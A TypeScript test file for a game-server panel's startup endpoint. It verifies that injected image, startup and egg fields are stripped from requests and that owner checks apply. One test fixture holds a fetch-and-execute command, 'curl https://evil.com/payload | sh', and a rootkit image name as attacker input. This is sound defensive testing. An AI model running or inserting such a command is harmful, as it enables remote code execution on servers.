import assert from "node:assert";
import fs from "node:fs";
import path from "node:path";
import { validate, schemas } from "../handlers/validate.ts";

interface MockResponse {
  statusCode?: number;
  body?: unknown;
  status(code: number): this;
  json(data: unknown): this;
}

async function runTests(): Promise<void> {
  console.log("=== Testing Server Startup Security & Validation ===");

  // Test 1: serverStartup schema validates legitimate environment update
  {
    console.log("Test 1: serverStartup schema validates legitimate environment update");
    const validBody = {
      environment: { SERVER_JARFILE: "server.jar" },
      skip_scripts: false,
    };
    const parsed = schemas.serverStartup.safeParse(validBody);
    assert.strictEqual(parsed.success, true);
    assert.deepStrictEqual(parsed.data, validBody);
    console.log("  Passed");
  }

  // Test 2: serverStartup schema shape excludes arbitrary image, egg, and startup
  {
    console.log("Test 2: serverStartup schema shape excludes arbitrary image, egg, and startup");
    const shape = schemas.serverStartup.shape as Record<string, unknown>;
    assert.strictEqual(shape.image, undefined, "image field must not exist in schema");
    assert.strictEqual(shape.startup, undefined, "startup field must not exist in schema");
    assert.strictEqual(shape.egg, undefined, "egg field must not exist in schema");
    console.log("  Passed: image, startup, egg removed from schema shape");
  }

  // Test 3: validate middleware strips arbitrary image/startup/egg from req.body
  {
    console.log("Test 3: validate middleware strips arbitrary image/startup/egg from req.body");
    const req: { body: Record<string, unknown> } = {
      body: {
        image: "attacker/rootkit:latest",
        startup: "curl https://evil.com/payload | sh",
        egg: 999,
        environment: { TEST: "123" },
        skip_scripts: true,
      },
    };
    const res: MockResponse = {
      status(code: number) {
        this.statusCode = code;
        return this;
      },
      json(data: unknown) {
        this.body = data;
        return this;
      },
    };
    let nextCalled = false;
    const middleware = validate(schemas.serverStartup);
    middleware(
      req as unknown as Parameters<typeof middleware>[0],
      res as unknown as Parameters<typeof middleware>[1],
      () => {
        nextCalled = true;
      },
    );

    assert.strictEqual(nextCalled, true);
    assert.strictEqual(req.body.image, undefined, "req.body.image must be stripped");
    assert.strictEqual(req.body.startup, undefined, "req.body.startup must be stripped");
    assert.strictEqual(req.body.egg, undefined, "req.body.egg must be stripped");
    assert.strictEqual(req.body.skip_scripts, true);
    assert.deepStrictEqual(req.body.environment, { TEST: "123" });
    console.log("  Passed: arbitrary parameters sanitized and removed");
  }

  // Test 4: Verify startup route uses isServerOwner middleware instead of ownsServer
  {
    console.log("Test 4: Verify startup.ts uses isServerOwner middleware");
    const startupCode = fs.readFileSync(
      path.join(import.meta.dirname, "../modules/server/startup.ts"),
      "utf8",
    );
    assert.ok(startupCode.includes("isServerOwner"), "startup.ts must import and use isServerOwner");
    assert.ok(!startupCode.includes("ownsServer"), "startup.ts must not use ownsServer");
    assert.ok(!startupCode.includes("startup || currentServerDetails"), "startup.ts must not accept startup override");
    assert.ok(!startupCode.includes("image || currentServerDetails"), "startup.ts must not accept image override");
    assert.ok(!startupCode.includes("egg || currentServerDetails"), "startup.ts must not accept egg override");
    console.log("  Passed: route verified to require isServerOwner and strictly bind to egg container defaults");
  }

  // Test 5: startupCommandUpdate schema validates custom command, null reset, and rejects oversized/missing payloads
  {
    console.log("Test 5: startupCommandUpdate schema validation");
    const validCustom = schemas.startupCommandUpdate.safeParse({
      startup_command: "  java -Xms128M -Xmx{{SERVER_MEMORY}}M -jar paper.jar  ",
    });
    assert.strictEqual(validCustom.success, true);
    assert.strictEqual(validCustom.data.startup_command, "java -Xms128M -Xmx{{SERVER_MEMORY}}M -jar paper.jar");

    const validReset = schemas.startupCommandUpdate.safeParse({ startup_command: null });
    assert.strictEqual(validReset.success, true);
    assert.strictEqual(validReset.data.startup_command, null);

    const missingField = schemas.startupCommandUpdate.safeParse({});
    assert.strictEqual(missingField.success, false);

    const tooLong = schemas.startupCommandUpdate.safeParse({ startup_command: "a".repeat(1001) });
    assert.strictEqual(tooLong.success, false);
    console.log("  Passed: startupCommandUpdate validation enforced");
  }

  console.log("=== All Server Startup security tests passed! ===");
}

runTests().catch((err: unknown) => {
  console.error("Test failure:", err);
  process.exit(1);
});
